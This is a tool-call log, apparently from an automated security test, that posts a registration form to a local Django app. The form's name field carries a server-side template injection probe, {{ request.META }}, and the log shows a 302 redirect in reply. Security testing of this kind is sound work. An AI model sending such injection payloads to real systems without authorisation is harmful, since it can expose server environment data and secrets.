# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_step1_meta_env_dump
- **Call ID**: 3IfK0CAp1Kbv2Jy9kGboFVecKGA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=tdPo4BuFBzGljGwIoJ6LKFD0qaPiMqXs
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=lb4TGPzGPzVS5wWswKzqupVA0Z1C6YTwEeJ7AgTbgYr3e2i0Kjv14UoqgZGKIeGO&name={{ request.META }}&password=SstiTest123!
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (515 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=tdPo4BuFBzGljGwIoJ6LKFD0qaPiMqXs
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 140

csrfmiddlewaretoken=lb4TGPzGPzVS5wWswKzqupVA0Z1C6YTwEeJ7AgTbgYr3e2i0Kjv14UoqgZGKIeGO&name=%7B%7B+request.META+%7D%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 98ns, connect: 191.441µs, server: 14.667093ms, total: 15.329511ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2551937348.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:19:17 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=nmatyv75qcew6w3qjg0ti2i9atuewnue; expires=Thu, 03 Dec 2026 04:19:17 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
